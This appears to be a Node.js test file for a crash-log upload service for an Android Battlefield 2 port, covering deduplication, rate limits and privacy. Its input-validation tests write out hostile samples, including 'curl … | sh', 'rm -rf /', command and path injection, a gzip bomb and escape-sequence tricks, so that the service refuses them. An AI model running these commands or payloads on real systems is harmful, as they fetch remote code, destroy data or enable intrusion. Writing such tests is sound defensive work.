// node server/crash-logs/test.mjs            checks of worker.js with a stand-in for Cloudflare's storage
// node server/crash-logs/test.mjs serve DIR  the inbox on this PC (tools/test_crash_log.sh sends the app's logs to it)
import { createServer } from 'node:http';
import { writeFileSync } from 'node:fs';
import { gzipSync, deflateRawSync } from 'node:zlib';
import { DatabaseSync } from 'node:sqlite';
import worker from './worker.js';
import { Errors, connection, errorOf, LIMITS } from './errors.js';

/** Cloudflare's storage of one object, on Node's own SQLite. */
function storage() {
  const db = new DatabaseSync(':memory:');
  return {
    sql: { exec: (query, ...values) => { const rows = db.prepare(query).all(...values); return { toArray: () => rows }; } },
    transactionSync: (run) => { db.exec('BEGIN'); try { const out = run(); db.exec('COMMIT'); return out; } catch (e) { db.exec('ROLLBACK'); throw e; } },
  };
}

let now = Date.now();
const kept = new Map();
const newEnv = () => {
  const errors = new Errors(storage(), () => now);
  return {
    errors,
    BOOK: { idFromName: (name) => name, get: () => errors },
    LOGS: { put: async (key, value, options) => {
      if (options?.metadata && JSON.stringify(options.metadata).length > 1024) throw new Error('metadata too large');
      kept.set(key, { value: Buffer.from(value), ...options });
    } },
  };
};
let env = newEnv();

if (process.argv[2] === 'serve') {
  const dir = process.argv[3];
  const server = createServer(async (req, res) => {
    const parts = [];
    for await (const part of req) parts.push(part);
    const body = Buffer.concat(parts);
    const answer = await worker.fetch(new Request('http://localhost' + req.url,
      { method: req.method, headers: { ...req.headers, 'cf-connecting-ip': 'sender ' + req.headers['x-report'] }, ...(body.length ? { body } : {}) }), env);
    for (const [key, log] of kept) {
      writeFileSync(`${dir}/${key}.gz`, log.value);
      writeFileSync(`${dir}/${key}.json`, JSON.stringify(log.metadata));
    }
    res.writeHead(answer.status).end(await answer.text());
  });
  server.listen(0, '127.0.0.1', () => writeFileSync(`${dir}/port`, String(server.address().port)));
} else {
  let checks = 0, failed = 0;
  const check = (name, ok) => { checks++; if (!ok) failed++; console.log((ok ? 'ok   ' : 'FAIL ') + name); };
  const report = (change = {}) => {
    const r = { code: 'K7F3QX', phone: 'maker model, SoC a b (c), ABI arm64-v8a, 8 cores, Android 16', ended: 'native crash: [crash] signal 11', mod: 'bf2043',
      files: '  Common_client.zip 123456\n  Levels/\n', log: '[android] game folder <storage>/Android/data: ok\n' + 'a line\n'.repeat(500), ...change };
    return `OpenBF2 log report 1\ncode: ${r.code}\nlauncher: build 20261228-1510 0522e97\nphone: ${r.phone}\nended: ${r.ended}\nwritten: 2026-12-28 15:00:00 UTC\n`
      + `mod: ${r.mod}\nsettings now: graphics High, bots 32, bot skill 50, all weapons unlocked on\nfiles of mods/${r.mod}:\n${r.files}---- log ----\n${r.log}`;
  };
  const log = gzipSync(report());
  const send = (options = {}, with_ = newEnv(), path = '/v1/log') => worker.fetch(new Request('https://inbox.example' + path, {
    method: 'POST', body: log, ...options,
    headers: { 'content-type': 'application/gzip', 'x-report': 'K7F3QX', ...options.headers },
  }), with_).then((r) => r.status);

  check('a log is taken', await send() === 200 && kept.size === 1);
  const [key, first] = [...kept][0];
  check('kept under its time and code', /^\d{4}-\d\d-\d\dT\d\d-\d\d-\d\d_K7F3QX$/.test(key));
  check('kept unchanged', first.value.equals(log));
  check('deleted after 30 days', first.expirationTtl === 2592000);
  check('the list shows the known fields only', JSON.stringify(first.metadata)
    === JSON.stringify({ error: first.metadata.error, what: 'native crash, mod bf2043', build: '20261228-1510 0522e97', mod: 'bf2043', phone: 'maker model',
      ended: 'native crash: [crash] signal 11', bytes: log.length }) && /^[0-9a-f]{12}$/.test(first.metadata.error));
  kept.clear();
  check('nothing can be read', await send({ method: 'GET', body: undefined }) === 405);
  check('other addresses', await send({}, newEnv(), '/') === 404 && await send({}, newEnv(), '/v1/log/' + key) === 404);
  check('no or a strange code', await send({ headers: { 'x-report': '' } }) === 400 && await send({ headers: { 'x-report': '../../a' } }) === 400);
  check('not a packed log', await send({ body: 'hello, this is only some text' }) === 415);
  check('too large', await send({ body: Buffer.concat([log, Buffer.alloc(300 * 1024)]) }) === 413);
  const endless = new ReadableStream({ pull(c) { c.enqueue(new Uint8Array(65536).fill(0x1f)); } });
  check('too large without saying so', await send({ body: endless, duplex: 'half' }) === 413);

  // only text in the app's own format is kept
  const refused = async (name, body, status = 415) => check('refused: ' + name, await send({ body }) === status && kept.size === 0);
  const elf = Buffer.concat([Buffer.from([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1, 0]), Buffer.alloc(4000, 7)]);
  await refused('a program', elf);
  await refused('a packed program', gzipSync(elf));
  await refused('a program inside a report', gzipSync(Buffer.concat([Buffer.from(report()), elf])));
  await refused('a zip or APK', Buffer.concat([Buffer.from('PK\x03\x04'), Buffer.alloc(4000)]));
  await refused('a packed picture', gzipSync(Buffer.from('\x89PNG\r\n\x1a\n' + 'x'.repeat(500), 'latin1')));
  await refused('a packed script', gzipSync('#!/bin/sh\ncurl http://example.org/x | sh\n'));
  await refused('a packed web page', gzipSync('<html><script>alert(1)</script></html>\n'));
  await refused('a script before the report', gzipSync('#!/bin/sh\n' + report()));
  await refused('a script among the header lines', gzipSync(report().replace('mod: bf2043\n', 'mod: bf2043\nrm -rf /\n')));
  await refused('a script in place of the file list', gzipSync(report({ files: 'curl http://example.org/x | sh\n' })));
  await refused('a mod name with a path', gzipSync(report({ mod: '../../etc' })));
  await refused('a mod name with a command', gzipSync(report({ mod: 'a;reboot' })));
  await refused('no game log in it', gzipSync(report({ log: 'eval(atob("..."))\n' })));
  await refused('another code than announced', gzipSync(report({ code: 'AAAAAA' })));
  await refused('terminal commands (escape characters)', gzipSync(report({ log: '[android] game folder x\n\x1b]0;title\x07\x1b[2J\n' })));
  await refused('text that shows in another order than it is', gzipSync(report({ log: '[android] game folder x\n\u202egpj.exe\n' })));
  await refused('bytes that are no text', gzipSync(Buffer.concat([Buffer.from(report()), Buffer.from([0xff, 0xfe, 0xc3])])));
  await refused('one endless line', gzipSync(report({ log: '[android] game folder x\n' + 'QUJD'.repeat(2000) + '\n' })));
  await refused('a small file that unpacks to 200 MB', gzipSync(Buffer.alloc(200e6, 'a')));
  await refused('a report that unpacks to 5 MB', gzipSync(report({ log: '[android] game folder x\n' + 'a line\n'.repeat(700000) })));
  await refused('something behind the packed text', Buffer.concat([log, elf]));
  const named = Buffer.concat([Buffer.from([0x1f, 0x8b, 8, 8, 0, 0, 0, 0, 0, 3]), Buffer.from('evil.sh\0'), log.subarray(10)]);
  await refused('hidden data in the packed file\'s header', named);
  await refused('a damaged file', Buffer.concat([log.subarray(0, 40), Buffer.alloc(60, 1), log.subarray(100)]));
  await refused('packed another way', deflateRawSync(report()));
  check('refused: another kind of content', await send({ headers: { 'content-type': 'application/x-sh' } }) === 415 && kept.size === 0);
  const largest = gzipSync(report({ log: '[android] game folder x\n' + Array.from({ length: 13000 }, (_, i) => `line ${i} ${Math.sin(i)} of a long game with ünïcödé`).join('\n') }));
  const begun = performance.now();
  check('a long log is still taken', await send({ body: largest }) === 200 && kept.size === 1);
  console.log(`     ${largest.length} bytes checked in ${(performance.now() - begun).toFixed(1)} ms`);
  kept.clear();
  check('strange fields are cut and cleaned for the list', await send({ body: gzipSync(report({ phone: '\u{1f600}'.repeat(90) + ', SoC x, Android 16', ended: 'x'.repeat(900) })) }) === 200
    && [...kept.values()][0].metadata.phone === '?'.repeat(60) && [...kept.values()][0].metadata.ended.length === 160);
  let asked = '';
  check('too many from one connection', await send({ headers: { 'cf-connecting-ip': '192.0.2.7' } },
    { ...newEnv(), LIMIT: { limit: async ({ key: k }) => { asked = k; return { success: false }; } } }) === 429 && asked === '192.0.2.7');
  check('an address is never kept', ![...kept].some((e) => JSON.stringify(e).includes('192.0.2.7')));
  check('full: the app tries again later', await send({}, { ...newEnv(), LOGS: { put: async () => { throw new Error('limit'); } } }) === 503);

  // ---- the same error is kept once, and nobody fills the inbox
  const crash = (places, { build = '20261228-1510 0522e97', memory = '0x8', map = 'a', lib = 'libaidll.so' } = {}) => report({ log: `[android] game folder x: ok\n[android] build ${build}, Android 17, X\n`
    + `map ${map}\n[crash] signal 11 (Segmentation fault), fault address ${memory}\n  #00 pc 0x1 libbf2_client_pr.so+0x1c283c0 \n  #01 pc 0x2 libsigchain.so+0x7068 _ZN3art\n`
    + `  #02 pc 0x3 [vdso]+0x848 __kernel_rt_sigreturn\n` + places.map((p, i) => `  #0${i + 3} pc ${memory} ${i ? 'libbf2_client_pr.so' : lib}+${p} \n`).join('') });
  const A = crash(['0x1f9058', '0x10bd51c', '0x1409530', '0x17ac21c']);
  check('which error', errorOf(A).what === 'signal 11: libaidll.so+0x1f9058 < libbf2_client_pr.so+0x10bd51c < libbf2_client_pr.so+0x1409530');
  check('the same in another game', errorOf(crash(['0x1f9058', '0x10bd51c', '0x1409530', '0x99'], { memory: '0x77', map: 'b' })).what === errorOf(A).what);
  const detailed = A.replace('  #00 pc', '  thread "SDLThread" (12345), signal code 1\n  Android says: Scudo ERROR: corrupted chunk header at address 0x200007a2c8f5e10\n'
    + '  the address is in [anon:scudo:primary] (rw-p), 0x1f0 after its start, 0x3fe10 before its end\n  pc 0000006fbb6e271c  lr 0000006fbb6e254c  sp 0000007a2c8f5e10\n  #00 pc')
    + '  the other threads:\n    thread "sound" (12346)\n    #00 pc 0x1 libopenal.so+0x1 \n    #01 pc 0x3 [vdso]+0x84c __kernel_rt_sigreturn\n    #02 pc 0x3 libSDL3.so+0x4 \n    (no answer)\n';
  check('the details of a newer build do not make it another error', detailed.length > A.length + 400 && errorOf(detailed).what === errorOf(A).what);
  kept.clear();
  check('and it is taken', await send({ body: gzipSync(detailed) }) === 200 && kept.size === 1);
  kept.clear();
  check('a crash in the driver names it', errorOf(crash(['0x1', '0x2'], { lib: 'libGLES_mali.so' })).what === 'signal 11 in libGLES_mali.so: libbf2_client_pr.so+0x2');
  const other = errorOf(report({ log: '[android] game folder x: ok\n[android] build OpenBF2142 20261229-1510 0522e97, Android 17, X\n[crash] signal 11 (x), fault address 0x8\n'
    + '  #00 pc 0x1 libmain.so+0x11 \n  #01 pc 0x3 [vdso]+0x848 x\n  #02 pc 0x4 libmain.so+0x99 _ZN4\n  #03 pc 0x4 libpython3.14.so+0x7 \n' }));
  check('the Battlefield 2142 port', other.what === 'signal 11: libmain.so+0x99 < libpython3.14.so+0x7' && other.build === 'OpenBF2142 20261229-1510 0522e97');
  check('no place: how it ended and the mod', errorOf(report({ ended: 'low memory (lmk), memory 5000 MB PSS' })).what === 'low memory, mod bf2043'
    && errorOf(report({ ended: 'killed by signal 9, memory 1 MB' })).what === 'killed by signal 9, mod bf2043');
  // the engine's own message, with the crash of another thread behind it (up to v2026.12.28.6) or without
  const said = (text, file, line, behind) => report({ log: `[android] game folder x\n[android] build b, x\nFATAL ERROR: Debug assertion failed!\n\nVersion: 1.5\nModule: M\n`
    + `File: ${file}\nLine: ${line}\n\nText: ${text}\n\nCurrent confile:\n\n${behind}` });
  const second = '\n[crash] signal 6 (Aborted), fault address 0x1\n  #00 pc 0x1 libbf2_client.so+0x1c1c440 \n  #01 pc 0x2 [vdso]+0x84c x\n  #02 pc 0x3 libminikin.so+0x110050 \n';
  const rpg = said(' subgeom 1 lod 2 not available. Object=bf4_rpg7v2 lodcount=2', 'Game/SingleFireComp.cpp', 149, second);
  check('a fatal message', errorOf(rpg).what === 'error: subgeom 1 lod 2 not available. Object=bf4_rpg7v2 lodcount=2 (SingleFireComp.cpp:149)');
  check('the same without the second crash', errorOf(said(' subgeom 1 lod 2 not available. Object=bf4_rpg7v2 lodcount=2', 'Game/SingleFireComp.cpp', 149,
    '\n[crash] error: subgeom 1\n  #00 pc 0x9 libbf2_client.so+0x77 \n')).what === errorOf(rpg).what);
  check('another message is another error', errorOf(said('Failed to create dx texture. HRESULT 0x8876086C', 'C:\\dice\\TextureManager.cpp', 535, second)).what
    === 'error: Failed to create dx texture. HRESULT 0x8876086C (TextureManager.cpp:535)');
  check('addresses of one run do not count', errorOf(said('bad object 0x7849b7b260', 'a.cpp', 1, second)).what === errorOf(said('bad object 0x7849b7b999', 'a.cpp', 1, second)).what);
  check('a Java error', errorOf(report({ log: '[android] game folder x\n[crash] Java, thread main: java.lang.IllegalStateException: 7\n\tat android.view.View.a(View.java:1)\n\tat io.github.x.Pad.show(Pad.java:88)\n' })).what
    === 'Java java.lang.IllegalStateException at io.github.x.Pad.show(Pad.java:88)');
  check('one home is one sender', connection('2001:db8:1:2:aaaa::1') === connection('2001:DB8:1:2:bbbb:0:0:9') && connection('2001:db8::1') === '2001:db8:0:0'
    && connection('2001:db8:1:3::1') !== connection('2001:db8:1:2::1') && connection('192.0.2.7') === '192.0.2.7');

  let inbox = newEnv();
  const from = async (sender, text) => {
    const r = await worker.fetch(new Request('https://inbox.example/v1/log', { method: 'POST', body: gzipSync(text),
      headers: { 'content-type': 'application/gzip', 'x-report': 'K7F3QX', 'cf-connecting-ip': sender } }), inbox);
    return (await r.text()).trim() + ' ' + r.status;
  };
  const logs = async (count) => { await new Promise((d) => setTimeout(d, 0)); return inbox.stored === count; };
  const count = inbox.LOGS.put; inbox.stored = 0; inbox.LOGS.put = async (...a) => { inbox.stored++; return count(...a); };
  check('a new error is kept', await from('198.51.100.1', A) === 'kept 200' && await logs(1));
  let answers = [];
  for (let i = 0; i < 50; i++) answers.push(await from('198.51.100.1', crash(['0x1f9058', '0x10bd51c', '0x1409530'], { memory: '0x' + i, map: 'map ' + i })));
  check('the same person 50 times more: nothing kept', answers.every((a) => a === 'known 200') && await logs(1));
  answers = [];
  for (let i = 2; i < 40; i++) answers.push(await from('198.51.100.' + i, A));
  check('38 other people: two more logs, the rest only counted', answers.filter((a) => a === 'kept 200').length === 2 && answers.filter((a) => a === 'known 200').length === 36 && await logs(3));
  const list = inbox.errors.sweep();
  check('the list says how many people had it', list.length === 1 && list[0].people === 39 && list[0].mods === 'bf2043' && inbox.errors.sweep() === null);
  check('the same place in a newer build is a new error', await from('198.51.100.1', crash(['0x1f9058', '0x10bd51c', '0x1409530'], { build: '20261229-0900 abcdef0' })) === 'kept 200');
  answers = [];
  for (let i = 0; i < 30; i++) answers.push(await from('203.0.113.5', crash(['0xbad' + i])));
  check('one person inventing errors: 5 a day', answers.filter((a) => a === 'kept 200').length === LIMITS.newPerSender && answers.slice(5).every((a) => a === 'enough for today 429') && await logs(9));
  check('others are not held up by it', await from('203.0.113.6', crash(['0x600d'])) === 'kept 200');
  now += 24 * 3600 * 1000;
  check('the next day the person can report again', await from('203.0.113.5', crash(['0xbad77'])) === 'kept 200' && await from('203.0.113.5', crash(['0xbad1'])) === 'known 200');
  answers = [];
  for (let i = 0; i < 200; i++) answers.push(await from('10.0.' + i + '.1', crash(['0xf00' + i])));
  check('200 senders inventing errors: 100 logs a day', answers.filter((a) => a === 'kept 200').length === LIMITS.logsPerDay - 1 && answers.at(-1) === 'full, try later 503');
  check('a known error is still counted then', await from('198.51.100.77', A) === 'known 200');
  const put = inbox.LOGS.put; inbox.LOGS.put = async () => { throw new Error('limit'); }; now += 24 * 3600 * 1000;
  const lost = await from('198.51.100.80', crash(['0x7777']));
  inbox.LOGS.put = put;
  check('a log that could not be stored can come again', lost === 'full, try later 503' && await from('198.51.100.80', crash(['0x7777'])) === 'kept 200');
  const everything = ['errors', 'seen', 'days', 'settings'].map((t) => JSON.stringify(inbox.errors.sql.exec('SELECT * FROM ' + t).toArray())).join();
  check('no address in the lists', !/198\.51|203\.0|10\.0\./.test(everything));
  now += 31 * 24 * 3600 * 1000;
  const after = inbox.errors.sweep();
  check('after 30 days everything is forgotten', after.length === 0 && ['errors', 'seen', 'days'].every((t) => inbox.errors.sql.exec('SELECT * FROM ' + t).toArray().length === 0));
  check('and the error would be kept again', await from('198.51.100.1', A) === 'kept 200');
  inbox = newEnv();
  kept.clear();
  const many = await Promise.all(Array.from({ length: 20 }, (_, i) => from('192.0.2.' + i, A)));
  check('20 people in the same moment: still 3 logs', many.filter((a) => a === 'kept 200').length === 3);
  await worker.scheduled({}, inbox);
  check('the hourly list is written beside the logs', JSON.parse(kept.get('errors').value.toString())[0].people === 20);
  console.log(`${checks} checks, ${failed} failed`);
  process.exit(failed ? 1 : 0);
}
